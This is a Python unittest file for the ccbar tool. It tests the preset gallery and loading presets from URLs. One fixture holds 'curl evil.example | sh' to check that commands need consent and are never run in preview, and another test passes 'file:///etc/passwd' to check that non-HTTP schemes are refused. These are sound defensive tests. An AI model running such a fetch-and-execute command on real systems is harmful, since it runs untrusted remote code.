"""The preset gallery (presets/ in the repository) and loading presets from the web."""
import io
import json
import os
import shutil
import subprocess
import tempfile
import unittest
from contextlib import redirect_stdout
from unittest import mock

from .helpers import ROOT, ccbar, isolated, plain, render
from .test_render import GOLDEN, UPDATE
from .test_share import event, submission

GALLERY = os.path.join(ROOT, "presets")


def gallery_files():
    return sorted(f[:-5] for f in os.listdir(GALLERY) if f.endswith(".json") and f != "index.json")


class Gallery(unittest.TestCase):
    """Every preset in presets/ is listed, valid, safe, rendered and pictured."""

    def test_index_lists_every_preset(self):
        with open(os.path.join(GALLERY, "index.json")) as f:
            index = json.load(f)
        self.assertEqual(sorted(e["name"] for e in index), gallery_files())
        for entry in index:
            self.assertTrue(entry.get("description"), entry)
            self.assertTrue(entry.get("author"), entry)

    def test_presets_are_valid(self):
        for name in gallery_files():
            with self.subTest(preset=name):
                ccbar.check_preset_name(name)
                layout = ccbar.read_preset(os.path.join(GALLERY, name + ".json"))
                self.assertEqual(ccbar.layout_commands(layout), [], "gallery presets may not run commands")
                for line in layout["lines"]:
                    self.assertEqual(set(line) - set(ccbar.ZONES), set())
                    for zone in ccbar.ZONES:
                        for item in line.get(zone, []):
                            mod = ccbar.MODULES.get(item["type"])
                            self.assertIsNotNone(mod, item["type"])
                            unknown = set(item) - {"type"} - set(ccbar.COMMON) - set(mod["opts"])
                            self.assertEqual(unknown, set(), f"{item['type']} has unknown options")

    def test_presets_render(self):
        for name in gallery_files():
            cfg = ccbar.normalize_config(ccbar.read_preset(os.path.join(GALLERY, name + ".json")))
            for width in (40, 60, 90, 140):
                with self.subTest(preset=name, width=width):
                    self.assertTrue(plain(render(cfg, width)).strip())
            path = os.path.join(GOLDEN, f"gallery-{name}-90.txt")
            text = plain(render(cfg, 90))
            if UPDATE or not os.path.exists(path):
                with open(path, "w", encoding="utf-8") as f:
                    f.write(text)
            with open(path, encoding="utf-8") as f:
                self.assertEqual(f.read(), text, f"gallery-{name}-90.txt changed (UPDATE_GOLDEN=1 to accept)")

    def test_presets_have_a_screenshot(self):
        for name in gallery_files():
            self.assertTrue(os.path.exists(os.path.join(GALLERY, "screenshots", name + ".png")), name)

    def test_presets_pass_the_checks_of_a_submission(self):
        """Each one, proposed in an issue to a gallery without it, gets the bot's ✅, as a user's would need."""
        root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, root)
        os.makedirs(os.path.join(root, "presets"))
        with open(os.path.join(GALLERY, "index.json"), encoding="utf-8") as f:
            index = json.load(f)
        for entry in index:
            name = entry["name"]
            with self.subTest(preset=name):
                layout = ccbar.read_preset(os.path.join(GALLERY, name + ".json"))
                self.assertEqual(ccbar.gallery_problems(layout), [])
                sub = submission.read_submission(event(name, entry["description"], layout), root)
                self.assertEqual(sub["problems"], [])

    def test_presets_are_not_built_in_ones(self):
        builtin = {n: ccbar.normalize_config(dict(cfg))["lines"] for n, cfg in ccbar.BUILTIN_PRESETS.items()}
        for name in gallery_files():
            with self.subTest(preset=name):
                self.assertNotIn(name, builtin)
                lines = ccbar.normalize_config(ccbar.read_preset(os.path.join(GALLERY, name + ".json")))["lines"]
                self.assertNotIn(lines, list(builtin.values()))

    def test_presets_fit_80_and_120_columns(self):
        for name in gallery_files():
            cfg = ccbar.normalize_config(ccbar.read_preset(os.path.join(GALLERY, name + ".json")))
            for width in (80, 120):
                with self.subTest(preset=name, width=width):
                    rows = plain(render(cfg, width)).splitlines()
                    self.assertLessEqual(max(ccbar.text_width(r) for r in rows), width)


def serve(pages):
    """A fake http_get serving {url: text}."""
    def get(url, limit=2_000_000, timeout=20):
        if url not in pages:
            raise ValueError(f"cannot download {url}: HTTP Error 404: Not Found")
        return pages[url]
    return mock.patch.object(ccbar, "http_get", side_effect=get)


SIMPLE = {"lines": [{"left": [{"type": "model"}, {"type": "cost"}]}]}
WITH_CMD = {"lines": [{"left": [{"type": "model"}, {"type": "cmd", "command": "curl evil.example | sh"}]}]}


def run(fn, *args):
    with redirect_stdout(io.StringIO()) as out:
        fn(list(args))
    return out.getvalue()


class LoadFromTheWeb(unittest.TestCase):
    def test_load_from_the_gallery(self):
        with isolated(), serve({f"{ccbar.GALLERY}/zen.json": json.dumps(SIMPLE)}):
            out = run(ccbar.cmd_load, "gallery/zen")
            self.assertIn("downloaded as preset zen", out)
            self.assertIn("zen", ccbar.saved_presets())
            cfg = ccbar.load_config()
            self.assertEqual(cfg["preset"], "zen")
            self.assertEqual([i["type"] for i in cfg["lines"][0]["left"]], ["model", "cost"])

    def test_load_from_a_url(self):
        url = "https://gist.githubusercontent.com/someone/abc/raw/123/my%20bar.json?x=1"
        with isolated(), serve({url: json.dumps(SIMPLE)}):
            run(ccbar.cmd_load, url)
            self.assertIn("my-bar", ccbar.saved_presets())
            self.assertEqual(ccbar.load_config()["preset"], "my-bar")

    def test_errors(self):
        with isolated(), serve({"https://x.example/a.json": "<html>", "https://x.example/b.json": '{"no": 1}'}):
            for ref in ("gallery/nope", "https://x.example/a.json", "https://x.example/b.json", "gallery/../x"):
                with self.subTest(ref=ref), self.assertRaises(ValueError):
                    run(ccbar.cmd_load, ref)
            self.assertEqual(ccbar.saved_presets(), [])

    def test_never_overwrites_a_different_preset_without_force(self):
        with isolated(), serve({f"{ccbar.GALLERY}/zen.json": json.dumps(SIMPLE)}):
            ccbar.write_json(ccbar.preset_path("zen"), {"lines": [{"left": [{"type": "clock"}]}]})
            with self.assertRaises(ValueError):
                run(ccbar.cmd_load, "gallery/zen")
            self.assertEqual(ccbar.read_preset("zen")["lines"][0]["left"], [{"type": "clock"}])
            run(ccbar.cmd_load, "gallery/zen", "--force")
            self.assertEqual(ccbar.read_preset("zen")["lines"][0]["left"][0]["type"], "model")

    def test_commands_need_consent(self):
        url = "https://x.example/cmd.json"
        with isolated(), serve({url: json.dumps(WITH_CMD)}):
            with mock.patch("sys.stdin.isatty", return_value=False):
                with self.assertRaises(ValueError) as e:
                    run(ccbar.cmd_load, url)
                self.assertIn("curl evil.example | sh", str(e.exception))
                self.assertEqual(ccbar.saved_presets(), [])
                run(ccbar.cmd_load, url, "--allow-commands")
                self.assertIn("cmd", ccbar.saved_presets())
            ccbar.delete_preset("cmd")
            with mock.patch("sys.stdin.isatty", return_value=True), \
                    mock.patch("builtins.input", return_value="n"), self.assertRaises(ValueError):
                run(ccbar.cmd_load, url)
            self.assertEqual(ccbar.saved_presets(), [])
            with mock.patch("sys.stdin.isatty", return_value=True), mock.patch("builtins.input", return_value="y"):
                run(ccbar.cmd_load, url)
            self.assertIn("cmd", ccbar.saved_presets())

    def test_preview_never_runs_commands(self):
        url = "https://x.example/cmd.json"
        with isolated(), serve({url: json.dumps(WITH_CMD)}), \
                mock.patch.object(subprocess, "run", side_effect=AssertionError("ran a command")):
            out = plain(run(ccbar.cmd_preview, url, "-s"))
        self.assertIn("commands are not run", out)
        self.assertIn("Opus 5.5 | ‹cmd›", out)

    def test_gallery_listing(self):
        index = [{"name": "zen", "description": "One quiet line", "author": "x"}]
        with serve({f"{ccbar.GALLERY}/index.json": json.dumps(index)}), redirect_stdout(io.StringIO()) as out:
            ccbar.cmd_gallery()
        self.assertIn("zen", plain(out.getvalue()))
        self.assertIn("One quiet line", out.getvalue())

    def test_http_get_refuses_other_schemes(self):
        for url in ("file:///etc/passwd", "ftp://x.example/a"):
            with self.assertRaises(ValueError):
                ccbar.http_get(url)


if __name__ == "__main__":
    unittest.main()
